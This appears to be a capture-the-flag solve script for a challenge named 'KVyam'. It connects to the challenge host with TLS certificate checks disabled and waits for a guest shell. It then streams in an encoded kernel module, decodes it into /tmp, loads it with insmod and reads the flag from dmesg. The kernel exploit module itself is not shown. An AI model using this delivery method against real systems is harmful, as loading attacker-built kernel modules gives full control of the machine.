#!/usr/bin/env python3
import argparse
import re
import ssl
import subprocess
import sys
import time
from pathlib import Path

from pwn import context, log, remote
from pwnlib.exception import PwnlibException

FLAG_RE = re.compile(rb"nite\{[^}\r\n]*\}")
PROMPT_RE = re.compile(rb"~ #")
ERROR_RE = re.compile(rb"fsdev|invalid module format|corrupted data|short read|"
                      rb"Unknown symbol|no L2 prompt", re.IGNORECASE)


def fail(msg, transcript=b""):
    log.failure(msg)
    if transcript:
        text = transcript.decode(errors="replace")
        print("--- transcript tail ---", file=sys.stderr)
        print(text[-2000:], file=sys.stderr)
    raise SystemExit(1)


def tls_context():
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx


def make_payload(root, module):
    helper = root / "make-netcat-payload.sh"
    if not helper.is_file():
        fail(f"missing payload helper: {helper}")
    if not module.is_file():
        fail(f"missing module: {module}")

    log.info(f"module: {module}")
    proc = subprocess.run(
        ["sh", str(helper), str(module)],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )
    stderr = proc.stderr.decode(errors="replace")
    if proc.returncode != 0:
        sys.stderr.write(stderr)
        fail("payload generation failed")

    expected_md5 = ""
    for line in stderr.splitlines():
        if line.startswith("Expected md5:"):
            expected_md5 = line.split(":", 1)[1].strip()
        elif line.startswith("  module:") or line.startswith("  md5:"):
            print(line, file=sys.stderr)

    if expected_md5:
        log.info(f"expected decoded md5: {expected_md5}")
    return proc.stdout, expected_md5


def open_connection(args):
    log.info(f"connecting to {args.host}:{args.port}")

    if args.tls == "on":
        return remote(
            args.host, args.port,
            ssl=True, ssl_context=tls_context(), timeout=15,
        ), b""

    if args.tls == "off":
        return remote(args.host, args.port, timeout=15), b""

    tube = remote(args.host, args.port, timeout=args.probe_timeout)
    try:
        first = tube.recv(timeout=args.probe_timeout)
    except EOFError:
        first = b""
    if first:
        log.info("plaintext nc endpoint")
        return tube, first

    tube.close()
    log.info("no plaintext greeting; trying TLS")
    return remote(
        args.host, args.port,
        ssl=True, ssl_context=tls_context(), timeout=15,
    ), b""


def recv_until(tube, pattern, timeout, buf):
    deadline = time.time() + timeout
    while time.time() < deadline:
        match = pattern.search(buf)
        if match:
            return match
        remaining = deadline - time.time()
        if remaining <= 0:
            break
        try:
            data = tube.recv(timeout=max(0.1, min(remaining, 1.0)))
        except EOFError:
            return None
        except OSError as exc:
            log.warning(f"receive error: {exc}")
            return None
        if data:
            buf.extend(data)
    return pattern.search(buf)


def main():
    root = Path(__file__).resolve().parent
    parser = argparse.ArgumentParser(description="Solve KVyam over nc")
    parser.add_argument("host")
    parser.add_argument("port", type=int)
    parser.add_argument("--module", type=Path,
                        default=root / "exploit.ko",
                        help="L2 module to load")
    parser.add_argument("--ssl", dest="tls", action="store_const", const="on",
                        help="force TLS")
    parser.add_argument("--no-ssl", dest="tls", action="store_const", const="off",
                        help="force plain TCP")
    parser.add_argument("--timeout", type=float, default=120,
                        help="seconds to wait for the flag after loading")
    parser.add_argument("--boot-timeout", type=float, default=90,
                        help="seconds to wait for the L2 shell prompt")
    parser.add_argument("--probe-timeout", type=float, default=5,
                        help="seconds to probe plain TCP before trying TLS")
    parser.set_defaults(tls=None)
    args = parser.parse_args()

    context.log_level = "info"

    log.info("generating payload")
    payload, expected_md5 = make_payload(root, args.module)

    tube = None
    buf = bytearray()
    try:
        tube, initial = open_connection(args)
        buf.extend(initial)

        tube.sendline(b"")
        log.info("waiting for L2 prompt")
        if not recv_until(tube, PROMPT_RE, args.boot_timeout, buf):
            tube.sendline(b"")
            if not recv_until(tube, PROMPT_RE, 10, buf):
                fail("no L2 prompt", buf)
        time.sleep(0.3)

        log.info("sending module")
        tube.sendline(b"stty -echo")
        time.sleep(0.3)
        tube.send(payload)
        tube.sendline(b"base64 -d /tmp/m.b64 | gunzip > /tmp/m.ko")
        tube.sendline(b"busybox md5sum /tmp/m.ko")
        tube.sendline(b"insmod /tmp/m.ko")
        time.sleep(0.5)
        tube.sendline(b"dmesg | tail -20")

        log.info("waiting for flag")
        if not recv_until(tube, FLAG_RE, args.timeout, buf):
            fail("flag not found", buf)
        if ERROR_RE.search(buf) and not FLAG_RE.search(buf):
            fail("console reported an error", buf)

        if expected_md5 and expected_md5.encode() not in buf:
            log.warning(f"expected md5 {expected_md5} not seen")

        flag = FLAG_RE.search(buf).group(0).decode(errors="replace")
        print(flag)
    except (EOFError, OSError, ssl.SSLError, PwnlibException) as exc:
        fail(str(exc), buf)
    finally:
        if tube is not None:
            tube.close()


if __name__ == "__main__":
    main()
